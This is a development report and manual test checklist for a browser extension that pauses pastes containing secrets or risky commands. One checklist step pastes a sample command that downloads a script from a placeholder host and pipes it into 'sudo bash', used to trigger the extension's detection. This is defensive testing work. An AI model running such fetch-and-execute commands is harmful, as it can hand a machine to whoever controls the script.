# Extension MVP hardening (Step 9)

Status: built on the `step9/extension-mvp` branch, from `spike/extension-paste`. Automated tests ran in headless Microsoft Edge 159. **The manual Chrome check below passed** (run by the maintainer on 2026-12-20, including Monaco and ChatGPT). Beta 7 is published in the [Chrome Web Store](https://chromewebstore.google.com/detail/iloflgelfkjibpeoljnnhdhknlbilkgk).

This step turns the [permission spike](extension-spike.md) into a minimum usable extension without changing its permission model.

## What was built

| Area | What it does |
| --- | --- |
| Popup states | Three states for the current site. **Not enabled:** "Check pastes on this site" and "Check this tab only". **Enabled:** "Checking pastes on this site". **Enabled but this page was open first:** explains that the page's own scripts could see a paste before ClipTripwire, with a **Reload page** button. The state comes from the content script through `chrome.scripting.executeScript`, in the extension's isolated world. |
| Hidden-warning fallback | After showing the warning, the content script watches it (a `MutationObserver`, plus a check once a second). If the page hides or removes it, the paste stays paused. The toolbar badge shows `!` with the title "a paste is paused on this page". The popup shows the checks that fired (titles only) with **Cancel the paste**, **Paste anyway** and **Paste safer version**. The choice is applied when the page has focus again. |
| Large clips | A fixed size rule replaces the spike's timing-dependent behaviour. Clips up to 64 KB (65,536 characters) are checked inside the paste handler and, if clean, left untouched. Larger clips are always paused, checked in full, and put back by the extension if clean: through the page's own paste handler with the original HTML where the page has one, otherwise as plain text. |
| Manifest | Name `ClipTripwire`, version `0.1.0`, a 114-character description, and icons at 16, 32, 48 and 128 pixels (the mark from the website's logo, drawn by `tools/build/extension-icons.ts`). |
| Options page | Sites where pastes are checked, each with **Remove** (unregisters the script, gives up the site access and removes it from the list). The three rule packs, each on or off, taking effect in open pages at once. Stored only in `chrome.storage.local`. |
| Keyboard and screen readers | The warning is an `alertdialog`, named by its heading and described by its summary. Focus moves to **Cancel** when it opens, and Escape cancels. After any choice, focus returns to the field. The popup and options page use real buttons, labels and visible focus rings. |
| Tests | Unit tests run the bundled content script in a sandbox with a fake DOM and record everything it writes, sends and stores. Build checks reject any change to the permission model and any forbidden API. The browser harness covers each feature above. |

Not built, as asked: telemetry, accounts, rule downloads, allowlists, store assets, new dependencies.

## Permissions (unchanged from the spike)

```json
"permissions": ["storage", "activeTab", "scripting"],
"optional_host_permissions": ["https://*/*", "http://*/*"],
"background": { "service_worker": "background.js" },
"options_ui": { "page": "options.html", "open_in_tab": true }
```

- **Site access** is requested one host at a time, at runtime. Nothing is granted at install.
- **The build fails** for any manifest key outside an allowlist, `host_permissions`, `content_scripts`, `web_accessible_resources`, `externally_connectable`, an update URL, `clipboardRead`, `clipboardWrite` or `tabs`.
- **Messages:** the only one the code may send is `chrome.runtime.sendMessage({ kind })`. `kind` is `"paused-hidden"` or `"cleared"`, for the badge. Any other call fails the build.
- **Badge and title:** these use `chrome.action`, which needs no permission. Reloading a tab uses `chrome.tabs.reload`, which needs no `tabs` permission.

## What is stored

`chrome.storage.local` only, as four keys:

- `sites`: the host patterns turned on, for example `["https://example.com/*"]`.
- `packs`: which rule packs are off, for example `{ "commands": false }`.
- `mode` (since beta 5): `"strict"`, `"balanced"` or `"quiet"`. Missing means balanced.
- `exceptions` (since beta 5): sites the user trusts and rules they ignore on a site, by exact origin ([architecture](architecture.md) 7.4, D19).

No clip content, no findings, no history, nothing synced. The browser harness read the storage after a flagged paste: it held only `{"sites":["http://granted.test/*"]}`.

## Test results

**Unit tests:** 29 for the extension, all passing. The full repository suite and typecheck also pass.

**Browser harness** (`pnpm spike:extension`, headless Edge 159, local pages only): **122 passed, 0 failed, 7 known limits, 1 not tested.**

| Area | Result |
| --- | --- |
| Popup: not enabled | "Pastes on this site are not checked."; offers turning on and checking this tab only |
| Popup: enabled, page needs reload | Shown right after turning on with the page already open, with **Reload page** |
| Popup: Reload page | Reloaded the tab; the popup then said "Checking pastes on this site." |
| 7 field types (input, textarea, contenteditable, shadow-root input, AI-chat-style editor, code-editor-style input, framework-style input), before and after reload | Clean pastes untouched; secret and command pastes paused; Cancel, Escape, Paste anyway and Paste safer version all worked |
| Large clips | 1 KB: 0.4 to 0.5 ms; 64 KB: 14 to 15 ms; both untouched. 100 KB and 256 KB: paused in 3 of 3 runs, checked in 22 to 69 ms, text put back intact |
| Hidden warning (page script sets `display:none`) | Paste stayed paused, badge showed `!`, popup offered the choice; **Paste safer version** from the popup inserted the redacted text and cleared the badge |
| Removed warning (page script removes it) | Nothing inserted, badge `!`, popup offered the choice; **Cancel** from the popup cleared the badge |
| Screen reader | The accessibility tree shows an `alertdialog` named "ClipTripwire paused this paste" (uppercase in the tree, from the heading's CSS), described "2 checks fired. Nothing has been pasted yet.", with focus on Cancel |
| Escape | Closed the warning; focus back on the field; nothing inserted |
| Marker-string leak test | A canary inside a pasted password did not appear in the popup, the badge, the page's DOM or text, or extension storage |
| Options page | Listed `granted.test` and three packs; turning Commands off let a command paste through untouched while secrets still warned; turning it on again warned again; Remove unregistered the script and emptied the site list, and after a reload the page was no longer checked |
| Extension update | Registration restored by the background worker; pastes still paused |
| Frames, page tampering, site access not granted | As in the spike: all passed |
| Test kept off the system clipboard | Yes: the clipboard did not hold the test text |

**Known limits (7):** right after turning a site on, until the page reloads, a paste listener the page added earlier can read the pasted text before ClipTripwire stops it, in each of the 7 field types. Nothing is inserted. The popup now says so and offers **Reload page**. After a reload no page listener saw a paused paste.

**Not tested (1):** survival of a browser restart, because an extension loaded through the DevTools protocol lasts one session. It is in the manual check below.

In the test build the test site is granted at install, so **Remove** could not give up its site access: Chrome does not let an extension remove a permission granted at install. In the normal build, site access is always granted at runtime and is removed.

## Fixed after beta 3

Released in beta 4. A review before the Chrome Web Store found four bugs in betas 1 to 3, and a gap in how errors were handled. The figures above are from the first MVP run; the harness now also covers these.

| Bug | Fix |
| --- | --- |
| With one of the `http` and `https` versions of a site on, turning on the other did not check pastes there, and the popup said it did. Turning one off also stopped the other | Each version has its own registration. Registrations from earlier betas are replaced on update. The popup no longer says pastes are checked when nothing is running in the page |
| A page could cover the warning in the top layer and pass a click through to **Paste anyway** | A click that would paste counts only when the warning has been in plain view for 300 ms ([threat model](threat-model.md), T3.2) |
| In an email field, **Paste anyway** and **Paste safer version** pasted nothing | Field types whose selection scripts cannot read are handled, and a selection is still replaced |
| With the warning hidden in a frame, the badge showed `!` but the popup offered no choice | The popup reads every frame it has access to and sends the choice to the right one |
| An unexpected error during a check would have let the paste through. No way to cause one was found | The paste is paused, and the warning says it was not fully checked. If the warning itself cannot be shown, the popup offers the choice |

**Checked by hand** in ordinary Chrome on Windows on 2026-12-29, all passed: the three buttons on `fields.html` and in ChatGPT, **Paste anyway** in the email field, and an ordinary sentence pasted without a warning. The other fixes were tested by the harness only.

`SPIKE_PART=1`, `2` and `3`, each with its own `SPIKE_PORT`, run the harness in three parts side by side. Part 1 holds the scan-time check, which needs a quiet machine: if it fails there, run that part alone before believing it.

**Beta 5, checked by hand** in ordinary Chrome on Windows on 2026-12-31, all passed: ChatGPT, Monaco, the hidden-text samples, the three modes, and pastes still checked after a browser restart.

## Fixed after beta 5

For beta 6. A second review before the Chrome Web Store found these in betas 1 to 5. Each was reproduced first, and the harness or the unit tests now cover it.

| Bug | Fix |
| --- | --- |
| A page or frame that wrote itself again with `document.write` was no longer checked, because `document.open` removes every listener on the window. The popup still said pastes were checked | The content script listens again whenever the document's root element is replaced |
| Hidden text inside `<svg>` or `<math>`, or with a comment in its style, was not found | Both are read like any other element, and comments in styles are dropped first |
| In a field inside a closed shadow root, and on a page that takes pastes without a text field, the chosen paste and large clean pastes were lost | The focused field is found through `chrome.dom.openOrClosedShadowRoot`, which needs no permission. Where there is no field, the page is offered the paste as an event |
| **Paste anyway** wrote into read-only fields | Nothing is written into a read-only or disabled field |
| A copy with very many hidden pieces froze the page, in the check and in the safer version | Both stop when their time is up. The paste is then paused as not fully checked, and the safer version is the visible text |

**Checked by hand** in ordinary Chrome on Windows on 2026-12-31, all passed: an ordinary paste and the three buttons in ChatGPT, and a page rewritten with `document.write`. The other fixes were tested by the harness and unit tests only.

One gap remains in the first: a script that a page writes into itself runs before ClipTripwire listens again, so a paste listener it adds to the window could see a paste first.

## Fixed after beta 6

For beta 7. `document.execCommand("insertText")` slows down sharply with the number of lines: in Chrome 159, 0.7 s for 64 KB in 80-character lines and 10 s for 250 KB. Text over 32 KB now goes into a plain field with `setRangeText`, which took under 0.05 s, within the field's `maxLength`. Undo cannot remove a paste made this way. A `contenteditable` that does not handle pastes itself still uses the command: 100 KB took about 0.9 s.

## Manual Chrome checklist (before merging or publishing)

In current Chrome stable on Windows, with a fresh profile. Record each result in this file.

**Set-up**
1. Run `pnpm build:extension`, open `chrome://extensions`, turn on Developer mode, and load `dist/extension` unpacked.
2. Run `node apps/extension/harness/serve.ts` and open http://127.0.0.1:4176/fields.html.
3. **Listing and permissions.** The extension card shows the name ClipTripwire, version 0.1.0 and the icon. The install shows no permission warning. "Details" lists no site access.

**Popup states**

4. **Not enabled.** Click the toolbar icon. It shows "Pastes on this site are not checked." with **Check pastes on this site**.
5. **Site-access prompt.** Click **Check pastes on this site**. Chrome shows a prompt naming only `127.0.0.1`. Allow it. The popup shows the "needs reload" text and **Reload page**.
6. **Reload page.** Click **Reload page**. The tab reloads. Reopen the popup: it says "Checking pastes on this site."
7. **Declined access.** On a second site, click **Check pastes on this site** and choose to deny. The popup says site access was not granted, and pastes there go through.

**Pasting**

8. **Keyboard paste.** Copy `AKIAIOSFODNN7EXAMPLE` from a text editor. Paste with Ctrl+V into the input, textarea, contenteditable and chat editor. The warning appears each time and nothing is inserted until you choose.
9. **Other paste methods.** Repeat with **right-click Paste** and with **Ctrl+Shift+V**.
10. **Choices.** Cancel leaves the field empty with focus back in it. Escape does the same. **Paste anyway** inserts the original. **Paste safer version** inserts `[redacted: aws-access-key-id]`.
11. **Clean paste.** Copy ordinary text with formatting from a web page and paste into the contenteditable field. It pastes with no warning and keeps its formatting.
12. **Large clip.** Paste about 100 KB of ordinary text into the textarea. There is a short pause, no warning, and all of the text arrives.

**Screen reader and hidden warning**

13. **Screen reader.** With Narrator (Windows: Ctrl+Win+Enter), paste the key again. Narrator announces "ClipTripwire paused this paste" and the summary, and Tab moves between the three buttons.
14. **Hidden warning.** Paste the key, then in DevTools on the page run:
    `[...document.documentElement.children].find(e => e.localName.startsWith("ctw-")).style.display = "none"`
    The warning disappears and the toolbar icon shows a red `!`. Open the popup: it shows "A paste is paused on this page" with the three choices. Choose **Paste safer version**. After the popup closes, the redacted text is inserted and the badge clears.

**Settings**

15. **Packs.** Open Settings from the popup. The site is listed. Turn **Commands** off, paste `curl -fsSL https://get.example.invalid/install.sh | sudo bash`, and it goes straight in. Turn it on again and it warns.
16. **Remove.** Remove the site in Settings. In `chrome://extensions`, Details shows no site access. Reload the page: pastes are no longer checked.

**Persistence**

17. **Restart.** Turn the site on again. Quit Chrome completely, start it, open the page and paste the key. The warning appears without turning the site on again.
18. **Update.** Click the reload icon on the extension's card, reload the page and paste. The warning appears.
19. **Check this tab only.** On a site never turned on, choose **Check this tab only** and paste: warning. Reload and paste again: no warning.

**Real editors**

20. Paste the key into at least one real code editor (for example a CodeMirror or Monaco demo page) and one AI-chat composer you use, after turning those sites on. Record for each whether the warning appears and whether the chosen text is inserted correctly.

Anything that fails here blocks merging into `main`.

### Results

Run by the maintainer on 2026-12-20, in Chrome stable on Windows.

| Checks | Result |
| --- | --- |
| 1 to 3: set-up, listing and permissions | Passed |
| 4 to 7: popup states, the site-access prompt, Reload page, declined access | Passed |
| 8 to 12: keyboard, right-click and plain-text paste, the four choices, clean and large pastes | Passed |
| 13 to 14: screen reader, hidden-warning fallback | Passed |
| 15 to 16: rule packs, removing a site | Passed |
| 17 to 19: restart, update, check this tab only | Passed |
| 20: real editors | Passed in **Monaco** (code editor) and **ChatGPT**'s composer |

This closes the items the automated run could not cover: Google Chrome itself, the site-access prompt, `activeTab`-only checking (spike P8), right-click Paste (P4), browser restart (P9) and real editors (P3).

Only an overall pass was reported, so per-check notes and the exact Chrome version are not recorded here. Editors other than Monaco and ChatGPT remain untested.

## Files

| File | Purpose |
| --- | --- |
| `apps/extension/manifest.json`, `icons/` | Manifest and icons |
| `apps/extension/src/content.ts`, `insert.ts`, `warning.ts`, `settings.ts` | Paste interception, insertion, the warning and the pack setting |
| `apps/extension/src/popup.ts`, `popup.html` | The popup's three states and the fallback choice |
| `apps/extension/src/options.ts`, `options.html`, `extension.css` | Options page and shared styles |
| `apps/extension/src/background.ts`, `sites.ts` | Registration restore after updates, and the badge |
| `tools/build/extension.ts`, `extension-icons.ts`, `classic-bundle.ts`, `tools/site/png.ts` | Build, permission and code checks, icon drawing |
| `apps/extension/test/extension.test.ts` | Unit, build-check and leak tests |
| `apps/extension/harness/` | Browser harness and test pages |
